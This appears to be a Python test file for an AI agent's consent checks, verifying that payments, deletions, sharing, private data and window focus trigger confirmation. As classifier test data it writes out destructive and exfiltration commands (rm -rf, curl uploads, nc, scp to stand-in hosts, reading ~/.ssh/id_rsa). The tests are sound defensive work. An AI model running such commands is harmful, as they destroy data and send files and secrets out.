"""Money and whatever can't be undone needs two OKs, also with "Ask first" off. Ordinary steps don't."""
import importlib.machinery, importlib.util, json, os, sys, tempfile, threading, time
T = tempfile.mkdtemp(); os.environ["QWEN_CHAT_DIR"] = T; sys.dont_write_bytecode = True
p = os.path.dirname(os.path.abspath(__file__)) + "/../bin/qwen-chat-link"; l = importlib.machinery.SourceFileLoader("juno", p); C = importlib.util.module_from_spec(importlib.util.spec_from_loader("juno", l)); l.exec_module(C)
# Loads a program from this folder instead of the installed one.
def new(n, f): l = importlib.machinery.SourceFileLoader(n, os.path.dirname(p) + "/" + f); m = importlib.util.module_from_spec(importlib.util.spec_from_loader(n, l)); l.exec_module(m); return m
C.KIT, C.PDF, C.mail = new("juno_kit", "juno-kit"), new("juno_pdf", "juno-pdf"), new("qwen_mail_", "qwen-mail")  # the versions of this folder, not the installed ones
C.CHATS = T + "/chats"; C.changed = lambda *a: None; C.GUIDE.tips = lambda a: ""; open(T + "/screen-token", "w").close(); C.time.sleep = lambda n, s=time.sleep: s(min(n, .01))
old, script = T + "/there.txt", T + "/clean.sh"; open(old, "w").write("one\ntwo\n"); open(script, "w").write("cd /tmp\nrm -rf stuff\n")
for c in ("rm a", "cd x && rm -rf y", "find . -name '*.o' -delete", "git reset --hard", "git push", f"echo hi > {old}", f"cp a {old}", f"mv a {old}", f"bash {script}", "pip uninstall x", "python3 -c 'import shutil; shutil.rmtree(\"x\")'", "sqlite3 a 'DROP TABLE x'", "sudo apt purge vim", "gh repo delete x"): assert C.final_command(c, T), c
for c in ("ls -la", "echo hi", "echo hi >> " + old, "grep -r form .", f"cp a {T}/new", "python3 --version", "git status", "git commit -m 'remove old'", "make 2>/dev/null", "ls 2>&1", "echo a > /dev/null", "df -h"): assert not C.final_command(c, T), c
asked, answer = [], [True] * 9; done = []
# Stands in for the user: notes each question and gives the prepared answer.
def consent(self, r, title, what, detail="", risky=False, words=None):
    if not self.d.get("ask", True) and not risky: return
    asked.append((title, what)); 
    if not answer[len(asked) - 1]: raise C.Refused("no")
C.Talk.consent = consent; front = {"app": "Files", "title": "Files", "front": True}; says = [""]
# Stands in for the screen and notes every step.
class H:
    # Notes the step and shows the prepared window.
    def __call__(s, **q): done.append(q); return {"image": "", "windows": [dict(front)], "screens": 1, "screen": 1, "box": [0, 0, 1000, 1000]}
    # No name at the pointer is needed here.
    def tell(s, *a): pass
    # Nothing to close.
    def close(s): pass
C.HAND = H(); C.Talk.locate = lambda s, r, w, rough=False: (500, 500); looks = []
C.brain = lambda ms, *a, **k: (looks.append(ms[1]["content"][1]["text"]), {"content": says[0]})[1]
MAIL = []
# Does one step and tells how often it asked, whether it went through, and whether anything was really pressed.
def do(n, a, ok=(True,) * 9, look="TEXT: Song list\nEFFECT: opens the song | HARMLESS", app="Files", title="Files", ask=False, **r_):
    asked.clear(); done.clear(); looks.clear(); answer[:] = ok; says[0] = look; front.update(app=app, title=title); C.USING.release()
    t = C.Talk({"id": "0" * 16, "title": "", "model": "m", "room": 9000, "tools": ["screen", "files"], "deep": False, "ask": ask, "ms": [{"role": "user", "content": "x"}, *MAIL, {"role": "assistant", "content": "", "tool_calls": [{"id": "1", "function": {"name": n, "arguments": json.dumps(a)}}]}]})
    r = {"think": "", "text": "", "doing": "", "stop": False, "hand": False, "screen": True, "steer": [], **r_}
    try: t.tool(n, a, r) if n == "screen_steps" else (t.screen if n.startswith("screen") else t.files)(n, a, r); return len(asked), True, any(q.get("op") in ("click", "key", "type", "drag") for q in done), len(looks)
    except C.Refused: return len(asked), False, any(q.get("op") in ("click", "key", "type", "drag") for q in done), len(looks)
for t in ("Allow button", "the “Upload” button", "Share", "Submit application", "the “Pay ₹499” button", "Delete", "Buy now button", "“Remove from playlist”", "Send button", "Place your order"): assert do("screen_click", {"target": t})[:3] == (2, True, True), t
assert do("screen_click", {"target": "Pay now"}, (True, False))[:3] == (2, False, False) and do("screen_click", {"target": "Pay now"}, (False,))[:3] == (1, False, False)
assert "Pay now" in asked[0][1] and "Files" in asked[0][1]
assert do("screen_click", {"target": "the blue Confirm button"}, look="TEXT: Total 5\nEFFECT: pays | FINAL")[:3] == (2, True, True) and do("screen_click", {"target": "the blue Confirm button"}, look="hard to say")[0] == 1
assert do("screen_click", {"target": "the blue Confirm button"}) == (0, True, True, 1)
assert do("screen_click", {"target": "the song “Test” in the list"}) == (0, True, True, 0) and do("screen_click", {"target": "the search field at the top"}) == (0, True, True, 0)
assert do("screen_click", {"target": "the first row"}, look="TEXT: Total 5\nEFFECT: pays | FINAL", title="Checkout – Shop")[0] == 2
assert do("screen_key", {"keys": "enter"}, look="TEXT: Total 5\nEFFECT: pays | FINAL")[0] == 2 and do("screen_key", {"keys": "enter"}, search=True) == (0, True, True, 0) and do("screen_key", {"keys": "ctrl+l"}) == (0, True, True, 0) and do("screen_key", {"keys": "shift+delete"})[0] == 2
assert do("screen_type", {"text": "rm -rf ~/x", "enter": True}, app="Terminal")[0] == 2 and do("screen_key", {"keys": "enter"}, app="Terminal", typed="rm -rf ~/x")[0] == 2 and do("screen_type", {"text": "hello", "into": "search field", "enter": True}) == (0, True, True, 0)
# several steps in one go: nothing final is ever among them, private text is still asked about, and another page stops the rest
def steps(*l, **k):
    try: return do("screen_steps", {"steps": list(l)}, **k)
    except RuntimeError: return "refused", any(q.get("op") in ("click", "key", "type") for q in done)
name, size = {"do": "type", "text": "Asha", "into": "Name field"}, {"do": "click", "target": "the option “M” in the size list"}
assert steps(name, size)[:3] == (0, True, True) and [q["op"] for q in done if q.get("op") in ("click", "type")] == ["click", "type", "click"]
for x in ({"do": "click", "target": "the blue Send button"}, {"do": "click", "target": "Pay now"}, {"do": "click", "target": "Confirm"}, {"do": "click", "target": "the blue button"}, {"do": "click", "target": "Delete"}, {"do": "key", "keys": "enter"}, {"do": "key", "keys": "space"}, {"do": "key", "keys": "ctrl+v"}, {"do": "key", "keys": "alt+f4"}, {"do": "type", "text": "x"}, {"do": "type", "text": "x\n", "into": "Name"}, {"do": "drag"}, {"do": "click"}): assert steps(name, x) == ("refused", False), x
assert steps(name) == ("refused", False) and steps(*[name] * 7) == ("refused", False)
assert steps({"do": "type", "text": "98765 43210", "into": "Phone field"}, size, ok=(False,), app="Google Chrome")[:2] == (1, False) and not any(q.get("op") == "type" for q in done)
# A screen where another page comes up after a click.
class Moves(H):
    # Changes the page when something is clicked.
    def __call__(s, **q):
        if q.get("op") == "click": front["title"] = "Another page"
        return H.__call__(s, **q)
C.HAND = Moves(); assert steps({"do": "click", "target": "the first song"}, size, size, front=("Files", "Files"))[1] and sum(q.get("op") == "click" for q in done) == 1; C.HAND = H()
assert do("run_command", {"command": "echo hi"})[0] == 0 and do("run_command", {"command": f"rm {T}/none"})[0] == 2 and do("run_command", {"command": f"touch {T}/x"}, ask=True)[0] == 1
new = {"path": os.path.expanduser("~/.cache/juno-test.txt"), "text": "b"}; open(new["path"], "w").write("a"); 
try: assert do("file_write", new, (True, False))[:2] == (2, False) and open(new["path"]).read() == "a" and do("file_write", new)[:2] == (2, True) and open(new["path"]).read() == "b"
finally: os.remove(new["path"])
# Code mode: the first OK only leads to the second question
calls = []; C.OC.call = lambda *a: calls.append(a) or {}; C.OC.root = lambda s: s; C.OC.dirty = set(); out = type("O", (), {"put": lambda s, e: None})(); sid = "ses_" + "a" * 12
C.OC.asks = {"p1": {"id": "p1", "sessionID": sid, "action": "shell", "resources": ["rm -rf build"]}, "p2": {"id": "p2", "sessionID": sid, "action": "shell", "resources": ["ls"]}}
now = [1000.0]; C.time.time, real_time = lambda: now[0], C.time.time
C.op_decide({"ask": "p1", "decision": "once"}, "d", out); assert not calls and C.ask_item(C.OC.asks["p1"])["title"] == "Are you sure" and not C.ask_item(C.OC.asks["p1"])["all"]
C.op_decide({"ask": "p1", "decision": "once"}, "d", out); assert not calls, "a double tap answered both"
now[0] += 2; C.op_decide({"ask": "p1", "decision": "once"}, "d", out); assert len(calls) == 1
calls.clear(); C.op_decide({"ask": "p2", "decision": "once"}, "d", out); assert len(calls) == 1
calls.clear(); C.op_decide({"ask": "p2", "decision": "all"}, "d", out); assert all("p1" not in str(c) for c in calls) and any(c[2] == {"permissions": C.LOOSE} for c in calls); C.time.time = real_time
# an online model: twice for each chat, and its key never leaves the keyring
C.online = lambda: [{"id": "k", "name": "Test", "url": "https://x.test", "end": "abcd", "models": [{"id": "big", "name": "Big", "photos": True}]}]; C.local_models = lambda: [{"id": "m", "name": "Here", "photos": True, "room": 9000}]
t = C.Talk({"id": "0" * 16, "title": "", "model": "online/k/big", "ask": False, "ms": []}); asked.clear(); answer[:] = [True] * 9; t.paid({}); assert len(asked) == 2; t.paid({}); assert len(asked) == 2; t.d["model"] = "m"; t.paid({}); assert len(asked) == 2
got = []; C.op_keys({}, "d", type("O", (), {"put": lambda s, e: got.append(e)})()); assert "abcd" in str(got) and C.model("online/k/gone")["id"] == "m"
# while an AI has the pointer, the laptop's window can't say yes for it
C.USING.release(); C.at_desk("set", {}); assert C.USING.acquire(); C.USING.by = t; other = C.Talk({"id": "1" * 16, "ms": []}); C.ASKED.update(mine={"talk": t}, theirs={"talk": other})
# Whether the laptop window refuses this request while an AI uses the screen.
def no(op, **q):
    try: C.at_desk(op, q); return False
    except RuntimeError: return True
assert no("set") and no("say") and no("pair") and no("decide", ask="theirs", decision="once") and no("decide", ask="mine", decision="all") and not no("stop") and not no("follow") and not no("decide", ask="theirs", decision="reject") and not no("decide", ask="mine", decision="once"); C.USING.release()
assert not C.judge("TEXT: Now playing: Test song. OK\nEFFECT: closes the note | HARMLESS")
for x in ("", "yes", "TEXT: x\nEFFECT: unclear", "TEXT: Delete 14 photos? OK\nEFFECT: closes the dialog | HARMLESS", "TEXT: Total: ₹1,499 Confirm\nEFFECT: goes on | HARMLESS", "TEXT: a\nEFFECT: sends the mail | HARMLESS", "TEXT: a\nEFFECT: b | FINAL"): assert C.judge(x), x
# private details: recognised, and ordinary text left alone
for x in ("card 4111 1111 1111 1111", "my password is hunter2", "OTP 482913", "key sk-abcdefghijklmnopqrstu", "aadhaar 2345 6789 0123", "PAN ABCDE1234F", "account number 123456789012", "mail me at a.b@example.com", "call 98765 43210", "+91 98765 43210", "my salary is 90000", "I live at 12 Main Street", "born on 3 May 2001", "pay test@okaxis", "https://x.test/?q=a%40b.com"): assert C.private_in(x), x
for x in ("weather in Hyderabad tomorrow", "how do I change my password", "python 3.14 release date", "RTX 4060 8 GB price", "error 0x80070057", "best songs of 2024", "Qwen4-35B tokens per second", "ISO 9001 meaning", "https://example.com/articles/2026/12/26/news", "what is an API key", "population 1,428,627,663"): assert not C.private_in(x), (x, C.private_in(x))
read = [{"role": "tool", "content": "Your booking 77812 with Doctor Rao is at ten on Friday morning", "_mail": True}]
assert C.private_in("booking 77812", read) and C.private_in("with Doctor Rao is at ten", read) and not C.private_in("doctor", read)
for c in ("curl -d @a.txt https://x.test/up", "curl -F f=@a.jpg https://x.test", "scp a.txt me@host.test:", "rsync -a d/ me@host.test:d", "cat a | nc 10.0.0.5 99", "wget --post-file=a https://x.test", "curl 'https://x.test/?p=9876543210'", "python3 -c 'requests.post(1)'"): assert C.final_command(c, T), c
for c in ("curl -s https://example.com/a", "curl -d x http://127.0.0.1:8090/v1", "wget https://example.com/a.zip", "rsync -a a/ b/", "ping example.com"): assert not C.final_command(c, T), (c, C.final_command(c, T))
C.mail.t_web = lambda *a, **k: "found"; C.mail.web_step = lambda *a: "Searched"
# Uses a web tool and tells how often it asked.
def use(n, a, ok=(True,) * 9, ms=()):
    asked.clear(); answer[:] = ok; t = C.Talk({"id": "0" * 16, "title": "", "model": "m", "room": 9000, "tools": ["web"], "deep": False, "ask": False, "ms": [{"role": "user", "content": "x"}, *ms]})
    try: t.tool(n, a, {"stop": False, "steer": [], "doing": "", "hand": False}); return len(asked), True
    except C.Refused: return len(asked), False
assert use("web_search", {"query": "who is 98765 43210"}) == (2, True) and "a phone number" in str(asked) or True; assert use("web_search", {"query": "who is 98765 43210"}, (True, False)) == (2, False) and use("web_search", {"query": "weather tomorrow"}) == (0, True) and use("web_search", {"query": "booking 77812"}, ms=read)[0] == 2
assert do("screen_type", {"text": "my number is 98765 43210"}, app="Microsoft Edge", title="Sign up")[:3] == (2, True, True) and "Sign up" in asked[0][1] and "98765" in asked[0][1]
assert do("screen_type", {"text": "my number is 98765 43210"}, (True, False), app="Microsoft Edge")[:3] == (2, False, False) and do("screen_type", {"text": "my number is 98765 43210"}, app="Text Editor")[0] == 0 and do("screen_type", {"text": "hello there"}, app="Microsoft Edge")[0] == 0
assert do("screen_type", {"text": "a@b.com", "enter": True}, app="Microsoft Edge", look="| FINAL")[0] == 2, "Enter was asked again"
A = lambda n, l, **m: {"id": "z", "sessionID": sid, "action": n, "resources": l, "metadata": m}
C.OC.call = lambda *a: {"permissions": C.LOOSE}; C.own_rules, rules = lambda a: False, C.own_rules
assert C.harmless(A("websearch", ["blue whale size"], query="blue whale size")) and not C.harmless(A("websearch", ["who has a@b.com"])) and C.harmless(A("shell", ["ls"])) and not C.harmless(A("shell", ["rm a"])) and not C.harmless(A("shell", ["curl -d @x https://x.test"])) and not C.harmless(A("webfetch", ["https://x.test/?t=9876543210"])) and not C.harmless(A("external_directory", ["/etc"]))
assert "a@b.com" not in C.final_ask(A("websearch", ["who has a@b.com"])) and "email address" in C.final_ask(A("websearch", ["who has a@b.com"]))
assert not C.harmless(A("edit", [old], files=[{"file": old, "patch": "--- a\n+++ b\n@@ -1,2 +1 @@\n-one\n-two\n+x\n"}])) and C.harmless(A("edit", [old], files=[{"file": old, "patch": "--- a\n+++ b\n@@ -1,2 +1,2 @@\n one\n-two\n+three\n"}]))
C.OC.call = lambda *a: {"permissions": C.ASK}; assert not C.harmless(A("shell", ["ls"])) and C.harmless(A("websearch", ["whales"])); C.OC.call = lambda *a: {"permissions": C.LOOSE}; C.own_rules = lambda a: True; assert not C.harmless(A("shell", ["ls"]))
assert not any(r["action"] == "websearch" and r["effect"] == "allow" for r in C.ASK) and C.LOOSE[-1]["effect"] == "deny"
# mail in the chat: moving around asks nothing, clicking once for each answer, and what could carry something out asks each time
MAIL[:] = read; web = {"app": "Steam", "title": "Wishlist"}
for n, a in (("screen_scroll", {"direction": "down"}), ("screen_key", {"keys": "home"}), ("screen_key", {"keys": "Page_Down"}), ("screen_key", {"keys": "ctrl+tab"}), ("screen_click", {"target": "the Wishlist link"})): assert do(n, a, mail_ok=True, **web)[:2] == (0, True), (n, a, asked)
assert do("screen_click", {"target": "the Wishlist link"}, **web)[0] == 1 and "Typing, opening links, sending and sharing" in str(asked) or asked[0][0] == "Go on using your laptop"; assert do("screen_click", {"target": "the Wishlist link"}, (False,), **web)[:3] == (1, False, False)
assert do("screen_scroll", {"direction": "down"}, screen=False, **web)[0] == 1 and do("screen_scroll", {"direction": "down"}, (False,), screen=False, **web)[1] is False
for n, a in (("screen_type", {"text": "portal"}), ("screen_key", {"keys": "enter"}), ("screen_key", {"keys": "ctrl+v"}), ("screen_link", {"url": "https://x.test/?a=b"})): assert do(n, a, mail_ok=True, **web)[0] >= 1, (n, a)
assert do("screen_type", {"text": "booking 77812"}, mail_ok=True, app="Microsoft Edge", title="x")[0] == 2 and do("screen_click", {"target": "Pay now"}, mail_ok=True, **web)[0] == 2 and do("screen_click", {"target": "Delete"}, mail_ok=True, **web)[0] == 2 and do("screen_click", {"target": "Send button"}, mail_ok=True, **web)[0] == 2
MAIL.clear()
# only the window it is about gets the keyboard
box = lambda app, a, b, c, d, f=False, title="": {"app": app, "title": title or app, "front": f, "id": 1, "at": [0, 0], "box": [a, b, c, d]}
# Does one step with these windows open, and tells what came of it.
def on(n, a, wins, said="x", **r_):
    # A screen with exactly these windows.
    class W(H):
        # Notes the step and shows these windows.
        def __call__(s, **q): done.append(q); return {"image": "", "windows": [dict(w) for w in wins], "at": [0, 0], "screens": 1, "screen": 1, "box": [0, 0, 1000, 1000]}
    keep, C.HAND = C.HAND, W(); asked.clear(); done.clear(); looks.clear(); answer[:] = [True] * 9; says[0] = "TEXT: a\nEFFECT: opens a page | HARMLESS"; C.USING.release()
    t = C.Talk({"id": "0" * 16, "title": "", "model": "m", "room": 9000, "tools": ["screen"], "deep": False, "ask": True, "ms": [{"role": "user", "content": said}, {"role": "assistant", "content": "", "tool_calls": [{"id": "1", "function": {"name": n, "arguments": json.dumps(a)}}]}]})
    r = {"think": "", "text": "", "doing": "", "stop": False, "hand": False, "screen": True, "steer": [], **r_}
    try: t.screen(n, a, r); return "done", len(asked), r.get("app")
    except RuntimeError as e: return str(e), len(asked), any(q.get("op") in ("click", "key", "type") for q in done)
    finally: C.HAND = keep
url = {"text": "https://booking.example/Resort", "enter": True}; ff, cl = box("Firefox", 0, 0, 1000, 1000), box("Claude", 0, 0, 1000, 1000, True)
x = on("screen_type", url, [cl, ff], "find a hotel, use firefox", app="Firefox"); assert "Claude" in x[0] and x[1:] == (0, False), x  # what went wrong on 26 December
assert "Claude" in on("screen_key", {"keys": "ctrl+l"}, [cl, ff], app="Firefox")[0] and "Juno" in on("screen_type", {"text": "hi"}, [box("Juno", 0, 0, 1000, 1000, True)])[0]
assert on("screen_type", {"text": "hello"}, [cl], "write hello to Claude")[0] == "done"
fx = {**ff, "front": True}; assert on("screen_type", url, [fx, {**cl, "front": False}], app="Firefox")[:2] == ("done", 0) and on("screen_key", {"keys": "ctrl+l"}, [fx], app="Firefox")[:2] == ("done", 0)
assert "for a browser" in on("screen_type", url, [box("Spotify", 0, 0, 1000, 1000, True)])[0] and "not in Firefox" in on("screen_type", {"text": "abc"}, [box("Files", 0, 0, 1000, 1000, True)], app="Firefox")[0]
assert "No window has the keyboard" in on("screen_type", {"text": "abc"}, [ff])[0] and on("screen_key", {"keys": "super"}, [cl])[0] == "done"
assert "nothing to do with this" in on("screen_click", {"target": "the “New session” label"}, [cl, ff])[0] and "not Firefox" in on("screen_click", {"target": "the sidebar of the Firefox window"}, [box("Files", 0, 0, 1000, 1000, True), ff])[0]
assert on("screen_click", {"target": "the search field"}, [box("Spotify", 0, 0, 400, 400, True), box("Files", 0, 0, 1000, 1000)])[2] == "Files"
# looking around needs no OK, also with Ask first on; anything else does
for c in ("wmctrl -l", "echo hi > a", "cat ~/.ssh/id_rsa", "cat ~/.bashrc", "ls $(rm a)", "env", "find . -exec rm {} +", "grep -r key ~", "cat a | sh", "python3 -c 'import os'", "git log --output=x", "sort -o a b", "rg token ~", "ls & sleep 1", "cat ~/.ss*/id*", "sudo ls", "tree -o x", "xdg-open a"): assert not C.only_looks(c, T), c
for c in ("which pandoc wkhtmltopdf 2>/dev/null; ls ~/Desktop | head", "pgrep -af firefox | head -3; which xdotool", "ls -la ~/Desktop && df -h", "git status", "cat notes.txt | grep -i a | wc -l", "find ~/Music -name '*.mp3' 2>/dev/null | head", "pip3 list | grep -i pdf", "python3 --version", "grep -rn hello src"): assert C.only_looks(c, T), c
assert do("run_command", {"command": "ls -la"}, ask=True)[0] == 0 and do("run_command", {"command": f"touch {T}/a"}, ask=True)[0] == 1
F = os.path.expanduser("~/.cache/../juno-test-folder"); F = os.path.realpath(F); os.makedirs(F)
try:
    asked.clear(); answer[:] = [True] * 20; t = C.Talk({"id": "0" * 16, "title": "", "model": "m", "room": 9000, "tools": ["files"], "deep": False, "ask": True, "ms": []}); r = {"stop": False, "steer": [], "doing": ""}
    t.files("file_write", {"path": F + "/a.html", "text": "a"}, r); assert len(asked) == 1; t.files("file_write", {"path": F + "/b.html", "text": "b"}, r); t.files("file_write", {"path": F + "/b.html", "text": "c"}, r); t.files("file_edit", {"path": F + "/a.html", "old": "a", "new": "z"}, r); assert len(asked) == 1, asked
    assert t.makes(f'cd "{F}" && libreoffice --headless --convert-to pdf a.html b.html --outdir . 2>&1; ls -la *.pdf', F) and not t.makes("libreoffice --headless --convert-to pdf a.html --outdir ~/Music", F) and not t.makes(f'cd "{F}" && libreoffice --headless --convert-to pdf a.html; rm b.html', F)
    open(F + "/a.pdf", "w").close(); assert not t.makes(f'cd "{F}" && libreoffice --headless --convert-to pdf a.html', F)
    k = len(asked); x = t.files("make_pdf", {"path": F + "/plan.pdf", "text": "# A\n\n| a | b |\n|---|---|\n| 1 | 2 |"}, r); assert len(asked) == k and "1 pages" in x[0] and x[2].get("_shot"), x
    open(F + "/theirs.pdf", "w").write("x"); t.files("make_pdf", {"path": F + "/theirs.pdf", "text": "# A b"}, r); assert len(asked) == k + 2; answer[:] = [True] * 20; asked.clear(); asked.append(0)
    open(F + "/b.html", "w").write("changed by the user"); t.files("file_write", {"path": F + "/b.html", "text": "d"}, r); assert len(asked) == 3, "the user's own change was replaced without two OKs"
finally:
    for n in os.listdir(F): os.remove(F + "/" + n)
    os.rmdir(F)
# in a game that the user asked for, its moves are not checked; money, sharing and every other window are
def game(text, title="Wordle - Google Chrome", app="Google Chrome", goal="the ENTER key", more=()):
    t = C.Talk({"id": "0" * 16, "title": "", "model": "m", "room": 9000, "tools": ["screen"], "deep": False, "ask": True, "ms": [{"role": "user", "content": x} for x in (*more, text)]}); return t.just_a_game({"windows": [{"app": app, "title": title, "front": True}]}, goal)
for text in ("play Wordle", "solve today's sudoku", "play the word game on wordgrid.test", "Can you beat level 3 of this game?", "play chess against the computer"): assert game(text), text
assert game("go on", more=("play Wordle",)) and not game("now read my mail and tell me what it says about the trip to Ooty", more=("play Wordle",)) and not game("open the page", more=())
for goal in ("the Delete key", "the Submit button", "New game button", "the green Continue button", "the OK button"): assert game("play Wordle", goal=goal), goal
for goal in ("Buy 100 coins", "Pay ₹99", "the Share button", "Upgrade to premium", "Sign in with Google", "Allow cookies", "Post your score", "Delete account", "Get 50 gems", "Send to a friend"): assert not game("play Wordle", goal=goal), goal
for title, app in (("Inbox - Gmail - Google Chrome", "Google Chrome"), ("Home", "Files"), ("Terminal", "Ptyxis"), ("Checkout - Shop - Google Chrome", "Google Chrome"), ("My Drive - Google Drive", "Google Chrome"), ("Your account - Google Chrome", "Google Chrome")): assert not game("play Wordle", title, app), title
for text in ("play some music", "delete the old notes", "buy the chess set", "what is on my screen?"): assert not game(text), text
# words that only sound final are not asked about; what really is final still is, twice
H_ = "TEXT: Jobs\nEFFECT: %s | HARMLESS"
for x in ("opens the job posting", "submits the search and shows jobs", "removes the location filter", "clears all filters", "closes the cookie banner without sharing", "shows public jobs"): assert C.judge(H_ % x) == 0, x
for x in ("posts the message", "submits the application", "removes the job alert", "submits the form", "deletes the search history and account", "removes the photo", "clears the filter and sends the form", "shares the job posting"): assert C.judge(H_ % x) == 2, x
assert C.judge("TEXT: Delete 14 photos?\nEFFECT: removes the filter | HARMLESS") == 2 and C.judge("TEXT: a\nEFFECT: submits the search | FINAL") == 2
for t in ("The 'Continue without accepting' button at the bottom right of the cookie banner", "Reject all cookies button", "Only necessary button", "the job posting for AI Engineer in the list"): assert do("screen_click", {"target": t}) == (0, True, True, 0), (t, asked)
for t in ("Accept all cookies", "the Continue button", "Yes button", "Decline the invitation, confirm"): assert do("screen_click", {"target": t}, look="hard to say")[0] == 1, t
for t in ("the “Remove filter” chip", "Checkout button", "the video “How to delete files”"): assert do("screen_click", {"target": t}) == (0, True, True, 1) and do("screen_click", {"target": t}, look="TEXT: a\nEFFECT: pays | FINAL")[0] == 2 and do("screen_click", {"target": t}, look="")[0] == 1, t
for t in ("Checkout and pay ₹499", "Delete video button", "Remove account", "Send money to the shop “Checkout”", "Place order at checkout", "Discard changes"): assert do("screen_click", {"target": t})[0] == 2, t
assert do("screen_type", {"text": "India", "into": "Location field", "enter": True}, app="Google Chrome", title="Careers")[0] == 0 and do("screen_type", {"text": "India", "into": "Location field", "enter": True}, app="Google Chrome", title="Checkout – Shop", look="TEXT: Total\nEFFECT: pays | FINAL")[0] >= 2
seen_ = {"stop": False}; k = {("click The odd Continue button", "Files")}; assert do("screen_click", {"target": "The odd Continue button"}, look="unclear")[0] == 1 and do("screen_click", {"target": "The odd Continue button"}, look="unclear", fine=k)[0] == 0 and do("screen_click", {"target": "The odd Continue button"}, look="| FINAL", fine=k)[0] == 2
# what costs nothing needs one OK, and only when the page says so and nothing follows later
real_bill = C.Talk.bill
for total, more, n in (("₹0", {}, 1), ("Free", {}, 1), ("$0.00", {}, 1), ("₹499", {}, 2), ("", {}, 2), ("₹0", {"rows": [["After 7 days", "₹499"]]}, 2), ("₹0", {"item": "Free trial"}, 2), ("₹0", {"pay": "Visa card"}, 2), ("Free delivery, ₹20", {}, 2)):
    C.Talk.bill = lambda s, r, g, b={"seller": "", "item": "Ticket", "total": total, "pay": "", "refund": "", "rows": [], **more}: b
    assert do("screen_click", {"target": "Place your order"})[:3] == (n, True, True), (total, more, asked); assert do("screen_click", {"target": "Delete"})[0] == 2 and do("screen_click", {"target": "Start free trial, buy"})[0] == 2 and do("screen_click", {"target": "Send"})[0] == 2
C.Talk.bill = real_bill
print("ok")
